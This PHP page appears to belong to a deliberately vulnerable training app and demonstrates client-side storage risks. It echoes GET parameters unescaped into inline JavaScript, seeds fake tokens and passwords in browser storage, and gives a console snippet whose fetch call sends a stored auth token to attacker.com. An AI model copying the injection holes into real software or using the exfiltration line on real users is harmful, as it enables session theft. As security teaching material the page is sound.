<?php
// DVPS - Client Storage Lab
$vuln = $_GET['vuln'] ?? 'localstorage';
$action = $_GET['action'] ?? '';
$key = $_GET['key'] ?? 'userData';
$value = $_GET['value'] ?? '';

if ($action === 'clear') {
    echo "<script>
        localStorage.clear();
        sessionStorage.clear();
        document.cookie = 'token=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/;';
        alert('All client storage cleared!');
    </script>";
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Client Storage Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>💾 Client Storage Lab</h1>
        <a href="../index.php">← Back to Client-Side Labs</a>

        <div class="vuln-type">
            <h3>Vulnerability Type: <?= ucfirst($vuln) ?> Exposure</h3>
            <p>Client-side storage can expose sensitive data if not properly secured</p>
        </div>

        <div>
            <a href="?vuln=localstorage">LocalStorage</a> |
            <a href="?vuln=sessionstorage">SessionStorage</a> |
            <a href="?vuln=cookies">Cookies</a> |
            <a href="?vuln=indexeddb">IndexedDB</a> |
            <a href="?action=clear">Clear All Storage</a>
        </div>

        <!-- Storage Controls -->
        <div class="storage-section">
            <h4>Store Data</h4>
            <form method="GET">
                <input type="hidden" name="vuln" value="<?= $vuln ?>">
                Key: <input type="text" name="key" value="<?= htmlspecialchars($key) ?>">
                Value: <input type="text" name="value" value="<?= htmlspecialchars($value) ?>" style="width: 300px;">
                <button type="submit">Store</button>
            </form>
        </div>

        <!-- Display Current Storage -->
        <div id="storageDisplay" class="result"></div>

        <script>
            // Store data based on vulnerability type
            const vulnType = '<?= $vuln ?>';
            const key = '<?= $key ?>';
            const value = '<?= $value ?>';

            if (key && value) {
                switch(vulnType) {
                    case 'localstorage':
                        // Store in localStorage (persistent)
                        localStorage.setItem(key, value);
                        break;
                    case 'sessionstorage':
                        // Store in sessionStorage (tab session)
                        sessionStorage.setItem(key, value);
                        break;
                    case 'cookies':
                        // Store in cookies
                        document.cookie = `${key}=${value}; path=/; max-age=3600`;
                        break;
                    case 'indexeddb':
                        // Store in IndexedDB
                        storeInIndexedDB(key, value);
                        break;
                }
            }

            // Display all client storage
            function displayStorage() {
                let output = '<h4>Current Client Storage:</h4>';

                // localStorage
                output += '<div style="background: #e2e8f0; padding: 10px; margin: 5px 0; border-radius: 5px;">';
                output += '<strong>localStorage:</strong><br>';
                for (let i = 0; i < localStorage.length; i++) {
                    const storageKey = localStorage.key(i);
                    output += `${storageKey}: ${localStorage.getItem(storageKey)}<br>`;
                }
                output += '</div>';

                // sessionStorage
                output += '<div style="background: #e2e8f0; padding: 10px; margin: 5px 0; border-radius: 5px;">';
                output += '<strong>sessionStorage:</strong><br>';
                for (let i = 0; i < sessionStorage.length; i++) {
                    const storageKey = sessionStorage.key(i);
                    output += `${storageKey}: ${sessionStorage.getItem(storageKey)}<br>`;
                }
                output += '</div>';

                // Cookies
                output += '<div style="background: #e2e8f0; padding: 10px; margin: 5px 0; border-radius: 5px;">';
                output += '<strong>Cookies:</strong><br>';
                output += document.cookie || 'No cookies';
                output += '</div>';

                document.getElementById('storageDisplay').innerHTML = output;
            }

            // IndexedDB functions
            function storeInIndexedDB(key, value) {
                const request = indexedDB.open('DVPSDatabase', 1);

                request.onerror = function(event) {
                    console.error('IndexedDB error:', event.target.error);
                };

                request.onupgradeneeded = function(event) {
                    const db = event.target.result;
                    if (!db.objectStoreNames.contains('storage')) {
                        db.createObjectStore('storage', { keyPath: 'key' });
                    }
                };

                request.onsuccess = function(event) {
                    const db = event.target.result;
                    const transaction = db.transaction(['storage'], 'readwrite');
                    const store = transaction.objectStore('storage');
                    store.put({ key: key, value: value });
                };
            }

            // Display storage on page load
            displayStorage();

            // Simulate sensitive data storage (COMMON MISTAKE)
            localStorage.setItem('authToken', 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.fake-jwt-token');
            localStorage.setItem('userPassword', 'supersecret123');
            sessionStorage.setItem('creditCard', '4111-1111-1111-1111');
            document.cookie = 'sessionId=abc123; path=/';
        </script>

        <div class="vuln-type">
            <h4>Client Storage Risks:</h4>
            <ul>
                <li><strong>Sensitive Data Exposure:</strong> Tokens, passwords, PII in storage</li>
                <li><strong>XSS to Storage Access:</strong> Malicious scripts can read all storage</li>
                <li><strong>No Encryption:</strong> Storage is not encrypted by default</li>
                <li><strong>Persistence:</strong> localStorage persists until explicitly cleared</li>
                <li><strong>Cross-Tab Access:</strong> Same-origin pages can access storage</li>
            </ul>

            <h4>Attack Scenarios:</h4>
            <ul>
                <li>XSS payload that reads localStorage and sends to attacker</li>
                <li>Physical access to device can extract storage</li>
                <li>Malicious browser extensions reading storage</li>
                <li>DNS rebinding attacks to access storage</li>
            </ul>

            <h4>Try in Console:</h4>
            <textarea style="width: 100%; height: 100px; font-family: monospace;">
// Read all localStorage
for (let i = 0; i < localStorage.length; i++) {
    console.log(localStorage.key(i) + ': ' + localStorage.getItem(localStorage.key(i)));
}

// Steal auth token via XSS
fetch('http://attacker.com/steal?token=' + localStorage.getItem('authToken'));

// Modify user data
localStorage.setItem('userRole', 'admin');
            </textarea>
        </div>
    </div>
</body>
</html>
